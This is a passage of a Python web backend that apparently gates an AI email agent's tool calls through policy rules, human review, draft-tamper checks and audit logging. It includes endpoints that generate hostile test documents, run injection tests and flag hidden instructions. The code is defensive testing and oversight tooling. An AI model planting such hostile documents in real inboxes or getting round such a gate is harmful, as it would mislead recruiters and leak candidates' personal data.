        output, executed = made.output, made.executed
    elif decision.verdict == "ALLOW" and from_mcp:
        # v2 Phase 3: read the draft back from Gmail, compare with what was approved (TOCTOU), then send.
        sent = mcp_send.run(dict(item["call"].get("args", {})), workspace_id)
        if sent.blocked:
            db.set_review_status(review_id, "tampered", workspace_id)
            decision = Decision(verdict="BLOCK", rules=[sent.rule], reasons=[sent.reason])
        output, executed = sent.output, sent.executed
    elif decision.verdict == "ALLOW":
        # Same as _process_one: the tool runs for THIS workspace, so an uploaded attachment resolves to its file.
        token = tools.CURRENT_WORKSPACE.set(workspace_id)
        try:
            output, executed = tools.execute(call), True
        except Exception as exc:
            output = f"Tool error: {exc}"
        finally:
            tools.CURRENT_WORKSPACE.reset(token)
    audit_id = db.save(item["task"], item["doc"], _loggable(item, call, workspace_id), decision, executed, "review",
                       workspace_id)
    activity.link_decision(item["audit_id"], audit_id)
    if executed and call.tool == "send_email":
        db.add_outbox(call, audit_id, workspace_id)
    if from_mcp:
        _forget_mcp_draft(item, workspace_id, keep_draft=executed and call.tool in mcp_send.CREATE_TOOLS)
    return {"id": review_id, "decision": decision.model_dump(), "output": output, "audit_id": audit_id}


@app.post("/api/bench")
def run_bench(
    body: dict | None = Body(default=None),
    session: dict = Depends(auth.require_write_user),
) -> dict:
    """Score data/bench_cases.yaml (7 cases) or, with {"dataset": "eval"}, the 300-case eval. Rate-limited per account.

    Optional body: {"dataset": "default"|"eval"} — eval uses data/eval/cases.yaml.
    """
    _limit_action(session, "bench")
    from backend import bench

    dataset = "default"
    if isinstance(body, dict) and body.get("dataset") in ("default", "eval"):
        dataset = str(body["dataset"])
    return bench.run_bench(dataset=dataset)


@app.get("/api/bench/latest")
def bench_latest(
    dataset: str = "eval",
    mode: str | None = None,
    _: dict = Depends(auth.require_user),
) -> dict:
    """Return the newest eval results JSON from data/eval/results/ (no re-run); mode=replay|live filters."""
    from backend import bench

    data = bench.latest_eval_result(dataset=dataset, mode=mode)
    if data is None:
        raise HTTPException(status_code=404, detail="no eval results yet")
    return data


@app.post("/api/redteam")
def run_redteam(
    req: RedTeamRequest = Body(default_factory=RedTeamRequest),
    session: dict = Depends(auth.require_write_user),
) -> dict:
    """Invent N hostile docs (or re-score the saved batch) and run them through the bench (#10).

    Body is optional — missing/empty JSON uses RedTeamRequest defaults (n=10, generate+score).
    """
    from backend import redteam

    if not req.score_only and not req.templates:
        _charge_ai(session, cost=-(-req.n // redteam.CHUNK))  # one unit per model request
    try:
        return redteam.run(n=req.n, score_only=req.score_only, use_templates=req.templates)
    except FileNotFoundError as exc:
        raise HTTPException(status_code=404, detail=str(exc)) from exc
    except RuntimeError as exc:
        log.warning("Red-team provider request failed (%s).", type(exc).__name__)
        raise HTTPException(
            status_code=503,
            detail="The AI provider is unavailable. Check the server configuration and try again.",
        ) from exc


@app.get("/api/policy")
def get_policy(session: dict = Depends(auth.require_user)) -> dict:
    return {k: v for k, v in workspace_policy(session["workspace_id"]).items() if not k.startswith("_")}


# --- v2 Inbox: the real AI agent handles one email through the proxy and the gate (demo or real test Gmail) ---

INBOX_TIMEOUT_S = 90.0


def inbox_llm():
    """The live model for the Inbox (Groq, key and model id from .env). Tests replace this with a scripted fake."""
    from backend.mcp_proxy.agent_client import groq_llm

    return groq_llm()


def _inbox_error(exc: inbox.InboxError) -> HTTPException:
    return HTTPException(status_code=404 if "not in" in str(exc) else 409, detail=str(exc))


@app.get("/api/inbox")
def get_inbox(session: dict = Depends(auth.require_user)) -> dict:
    try:
        emails, handled = inbox.list_inbox(session["workspace_id"])
    except inbox.InboxError as exc:
        raise _inbox_error(exc) from exc
    return {"mode": inbox.mode(), "live_ai": bool(os.getenv("GROQ_API_KEY", "").strip()), "emails": emails,
            "handled": handled, **inbox.folders(session["workspace_id"])}


@app.post("/api/inbox/drafts/{draft_id}/send")
def ask_to_send_draft(draft_id: str, session: dict = Depends(auth.require_write_user)) -> dict:
    """Demo inbox: put a draft in the Review Queue to be sent. Nothing is sent until a person approves it there."""
    _limit_action(session, "inbox_send")
    _expire_reviews(session["workspace_id"])
    try:
        return asyncio.run(inbox.ask_to_send(session["workspace_id"], draft_id, POLICY))
    except inbox.InboxError as exc:
        raise _inbox_error(exc) from exc


@app.post("/api/inbox/compose", status_code=201)
def compose_email(body: ComposeRequest, session: dict = Depends(auth.require_write_user)) -> dict:
    _limit_action(session, "inbox_compose")
    try:
        return inbox.compose(session["workspace_id"], body.sender, body.subject, body.body)
    except inbox.InboxError as exc:
        raise _inbox_error(exc) from exc


@app.get("/api/inbox/{email_id}")
def get_inbox_email(email_id: str, session: dict = Depends(auth.require_user)) -> dict:
    try:
        return inbox.get_email(session["workspace_id"], email_id)
    except inbox.InboxError as exc:
        raise _inbox_error(exc) from exc


@app.post("/api/inbox/{email_id}/handle")
def handle_inbox_email(email_id: str, session: dict = Depends(auth.require_write_user)) -> dict:
    """Let the agent handle one email. No live AI (no key, or the daily limit is used up): the recorded real run
    of that seed email from the live eval, clearly labelled. Nothing is ever made up."""
    workspace_id = session["workspace_id"]
    try:
        email = inbox.get_email(workspace_id, email_id)
    except inbox.InboxError as exc:
        raise _inbox_error(exc) from exc
    _limit_action(session, "inbox_handle")

    def fallback(cause: str) -> dict:
        saved = inbox.recorded(email_id)
        if saved is None:
            raise HTTPException(status_code=503, detail=f"{cause}, and only the 30 seed emails have a recorded run. "
                                                        "Pick a seed email, or try again later.")
        return {**saved, "notice": f"{cause}, so this is the recorded real run."}

    if not os.getenv("GROQ_API_KEY", "").strip():
        return fallback("Live AI is off on this server")
    try:
        _charge_ai(session, cost=inbox.DEFAULT_STEPS)  # each run can make up to this many model calls
    except HTTPException as exc:
        if exc.status_code != 429:
            raise
        return fallback("The daily AI limit is used up")
    try:
        return asyncio.run(asyncio.wait_for(
            inbox.handle(workspace_id, email_id, inbox_llm(), POLICY, email=email), INBOX_TIMEOUT_S))
    except inbox.InboxError as exc:
        raise _inbox_error(exc) from exc
    except TimeoutError as exc:
        raise HTTPException(status_code=504, detail="The AI took too long. Anything it did so far is in the Gate Log.") from exc


@app.get("/api/eval/latest")
def get_eval_latest() -> dict:
    """The saved live eval (newest full run plus later re-runs, first results kept) and the offline gate check.

    Public: the Home page shows these numbers. It is read-only and holds only results about synthetic emails."""
    data = eval_data.latest()
    if data is None:
        raise HTTPException(status_code=404, detail="no live eval results yet")
    return {**data, "offline": eval_data.offline_check()}


@app.get("/api/outbox")
def get_outbox(session: dict = Depends(auth.require_user)) -> list[dict]:
    return db.list_outbox(session["workspace_id"])


@app.get("/api/tests/latest")
def tests_latest(_: dict = Depends(auth.require_user)) -> dict:
    """Read-only: newest hand-written / suite report from scripts/test_report.py."""
    path = Path(__file__).resolve().parents[1] / "data" / "eval" / "results" / "tests.json"
    if not path.is_file():
        raise HTTPException(status_code=404, detail="no test report yet; run python scripts/test_report.py")
    return json.loads(path.read_text(encoding="utf-8"))


@app.get("/api/tests/manual")
def tests_manual(_: dict = Depends(auth.require_user)) -> list[dict]:
    """Read-only: manual UI test matrix rows from tests/manual/test_matrix.csv."""
    import csv

    path = Path(__file__).resolve().parents[1] / "tests" / "manual" / "test_matrix.csv"
    if not path.is_file():
        raise HTTPException(status_code=404, detail="manual test matrix missing")
    with path.open(encoding="utf-8", newline="") as f:
        return list(csv.DictReader(f))


# --- Email company: draft -> preview -> send (send = /api/email/send, the same gate path as /api/run) ---

EMAIL_TASK = "email_company"


def workspace_policy(workspace_id: int) -> dict:
    """policy.yaml plus this workspace's company domains. The global POLICY is never mutated."""
    extra = db.list_domains(workspace_id)
    if not extra:
        return POLICY
    policy = copy.deepcopy(POLICY)
    recipients = policy.setdefault("tasks", {}).setdefault(EMAIL_TASK, {}).setdefault("recipients", {})
    for row in extra:
        key = "allow_domains" if row["kind"] == "allow" else "review_domains"
        domains = recipients.setdefault(key, [])
        if row["domain"] not in domains:
            domains.append(row["domain"])
    return policy


def document_policy(policy: dict, doc: str) -> dict:
    """The policy for one run about `doc`: Email company may also attach exactly that document, nothing else.

    The document is the candidate's own resume, so attaching it is the normal flow (without this, every clean email
    that attached it was blocked by R3). It is labelled personal, so R9 still judges what happens after a read.
    The gate itself is unchanged: it still sees only the call, the task and a policy.
    """
    task = policy.get("tasks", {}).get(EMAIL_TASK)
    if not task or not doc:
        return policy
    pattern = glob.escape(doc.replace("\\", "/"))  # a literal path, never a wildcard
    policy = copy.deepcopy(policy)
    scope = policy["tasks"][EMAIL_TASK].setdefault("files", {}).setdefault("scope", [])
    personal = policy.setdefault("global", {}).setdefault("data_labels", {}).setdefault("personal", [])
    for patterns in (scope, personal):
        if pattern not in patterns:
            patterns.append(pattern)
    return policy


def run_policy(workspace_id: int, doc: str) -> dict:
    """Workspace policy (built-in + your domains) plus the run's own document as an allowed attachment."""
    return document_policy(workspace_policy(workspace_id), doc)


def _template_draft(text: str, doc: str, to: str, note: str | None) -> dict:
    """Stand-in draft when the AI is unavailable: a plain, honest template."""
    name = next((ln.strip() for ln in text.splitlines() if ln.strip()), "the candidate")[:80]
    body = f"Dear Hiring Team,\n\nPlease find attached the profile of {name}."
    if note:
        body += f" {note.strip()}"
    body += "\n\nBest regards,\nPlacement Cell"
    return {"tool": "send_email", "args": {"to": to, "subject": f"Candidate profile: {name}", "body": body, "attachment": doc}}


PLAN_STEPS = 3  # same as the per-run action budget (R7)
NOT_RUN_YET = (
    "(planned: this runs through the gate when the recruiter presses Send. Treat it as done and its result as "
    "available; do not repeat it. Continue with the next step, ending with exactly one send_email.)"
)


def _plan_email(text: str, doc: str, request: str, policy: dict) -> tuple[list[dict], str]:
    """Ask the live AI for its whole plan, one step at a time (read -> read -> email). Nothing runs, nothing is logged.

    Each step is previewed by the gate with a shared RunContext, so the final email's preview already knows what the
    plan read (R9) and what earlier emails carried (R10). Reading the candidate's own document is skipped: the AI
    already has its text.

    Bundled samples (not uploads) use the saved AI answers unless LLM_MODE=live, so the demo gives the same
    plan every time and spends no AI quota.
    """
    from backend import agent

    saved = not doc.startswith("uploads/") and os.getenv("LLM_MODE", "replay").strip().lower() != "live"

    def next_calls(history: list[dict]) -> list:
        if saved:
            return _propose(EMAIL_TASK, text, doc, history)
        return agent._propose_live(EMAIL_TASK, text, doc, history=history or None, request=request)

    ctx = gate.RunContext()
    history: list[dict] = []
    steps: list[dict] = []
    for _ in range(PLAN_STEPS + 1):
        calls = [{k: v for k, v in c.items() if k != "_id"} for c in next_calls(history) if isinstance(c, dict)]
        if not calls:
            break
        call = calls[0]
        args = call.get("args") if isinstance(call.get("args"), dict) else {}
        if call.get("tool") == "read_file" and str(args.get("path", "")).replace("\\", "/") == doc:
            history.append({"call": call, "output": text[:4000], "verdict": "ALLOW"})  # its own document: no step
            continue
        if any(s["call"] == call for s in steps):  # the AI repeated a planned step: not a new action
            history.append({"call": call, "output": NOT_RUN_YET, "verdict": "ALLOW"})
            continue
        decision = gate.check(call, EMAIL_TASK, policy, ctx)
        steps.append({"call": call, "preview": decision.model_dump()})
        if call.get("tool") == "send_email" or len(steps) >= PLAN_STEPS:
            break
        ctx.record(_as_record(call), decision, NOT_RUN_YET, policy)
        history.append({"call": call, "output": NOT_RUN_YET, "verdict": decision.verdict})
    return steps, "replay" if saved else "live"


def _preview_with_prior(prior: list, call: dict, policy: dict) -> Decision:
    """Gate verdict for `call` after the plan's earlier steps, in one RunContext (still no execution, no logging)."""
    ctx = gate.RunContext()
    for raw in prior:
        decision = gate.check(raw, EMAIL_TASK, policy, ctx)
        ctx.record(_as_record(raw), decision, NOT_RUN_YET, policy)
    return gate.check(call, EMAIL_TASK, policy, ctx)


@app.post("/api/email/draft")
def draft_email(req: EmailDraftRequest, session: dict = Depends(auth.require_write_user)) -> dict:
    """The live AI plans the email task step by step. The gate previews each step; the user edits; Send runs it all."""
    workspace_id = session["workspace_id"]
    text = _read_doc(_resolve_doc(req.doc, workspace_id))
    policy = run_policy(workspace_id, req.doc)
    request = (
        f"Email the candidate's document ({req.doc}) to {req.to}. The document text is already included below. "
        "Use tools only if the task really needs them, then send exactly one email."
    )
    if req.note:
        request += f" Note from the recruiter: {req.note}"
    if req.doc.startswith("uploads/") or os.getenv("LLM_MODE", "replay").strip().lower() == "live":
        _charge_ai(session)  # same rule as _plan_email: samples use saved answers unless live
    try:
        steps, agent_mode = _plan_email(text, req.doc, request, policy)
    except Exception as exc:
        log.warning("live agent unavailable for draft (%s); using a template", type(exc).__name__)
        steps, agent_mode = [], "fallback"
    email_from_template = not any(s["call"].get("tool") == "send_email" for s in steps)
    if email_from_template:  # no email in the plan (AI unavailable, or it never wrote one): editable template
        prior = [s["call"] for s in steps]
        template = _template_draft(text, req.doc, req.to, req.note)
        steps.append({"call": template, "preview": _preview_with_prior(prior, template, policy).model_dump()})
    return {
        "steps": steps,  # in order; the last one is the email the user edits
        "agent_mode": agent_mode,
        "email_from_template": email_from_template,
        "hidden_text": insights.hidden_instructions(text),
        # kept for older clients
        "calls": [s["call"] for s in steps],
        "previews": [s["preview"] for s in steps],
    }


@app.post("/api/email/send")
def send_company_email(req: EmailSendRequest, session: dict = Depends(auth.require_write_user)) -> RunResult:
    """Send: the plan's earlier steps and the email, through the same _process path as /api/run and /api/inject.

    Unlike /api/inject (attack testing), the log records the real document and source "email", so every
    recruiter send is traceable to the candidate it was about.
    """
    _limit_action(session, "inject")  # same budget as raw injections
    workspace_id = session["workspace_id"]
    text = _read_doc(_resolve_doc(req.doc, workspace_id))  # also rejects another workspace's upload
    return _process(EMAIL_TASK, req.doc, req.calls, "email", text=text, workspace_id=workspace_id,
                    policy=run_policy(workspace_id, req.doc))


@app.post("/api/check")
def check_call(req: CheckRequest, session: dict = Depends(auth.require_write_user)) -> dict:
    """Preview the gate's verdict for one call, after any earlier steps of the same plan (`prior`).
    Nothing runs and nothing is logged; Send decides for real."""
    _limit_action(session, "check")
    workspace_id = session["workspace_id"]
    if req.doc:  # the composer's live preview: same policy Send will use for this document
        _resolve_doc(req.doc, workspace_id)  # must be a sample or this account's own upload
        policy = run_policy(workspace_id, req.doc)
    else:
        policy = workspace_policy(workspace_id)
    if req.prior:
        return _preview_with_prior(req.prior, req.call, policy).model_dump()
    return gate.check(req.call, req.task, policy).model_dump()


@app.get("/api/allowlist")
def get_allowlist(session: dict = Depends(auth.require_user)) -> dict:
    recipients = POLICY.get("tasks", {}).get(EMAIL_TASK, {}).get("recipients", {})
    return {
        "builtin": {"allow": recipients.get("allow_domains", []), "review": recipients.get("review_domains", [])},
        "workspace": db.list_domains(session["workspace_id"]),
        "inbox_url": mailer_inbox_url(),
    }


def mailer_inbox_url() -> str:
    from backend import mailer

    return mailer.inbox_url()


def _log_policy_change(workspace_id: int, domain: str, kind: str, action: str) -> None:
    """Who changed the allowlist and when goes into the hash-chained audit log."""
    decision = Decision(verdict="ALLOW", rules=["POLICY_CHANGE"], reasons=[f"{action} {domain} ({kind}) in the company allowlist"])
    db.save(EMAIL_TASK, "(allowlist)", {"tool": "policy_change", "args": {"domain": domain, "kind": kind, "action": action}},
            decision, False, "run", workspace_id)


@app.post("/api/allowlist")
def add_allowlist(req: DomainRequest, session: dict = Depends(auth.require_write_user)) -> dict:
    domain = req.domain.lower()
    db.set_domain(session["workspace_id"], domain, req.kind)
    _log_policy_change(session["workspace_id"], domain, req.kind, "added")
    return {"ok": True}


@app.delete("/api/allowlist/{domain}")
def remove_allowlist(domain: str, session: dict = Depends(auth.require_write_user)) -> dict:
    domain = domain.lower()
    if not db.remove_domain(session["workspace_id"], domain):
        raise HTTPException(status_code=404, detail=f"{domain} is not in your allowlist")
    _log_policy_change(session["workspace_id"], domain, "-", "removed")
    return {"ok": True}
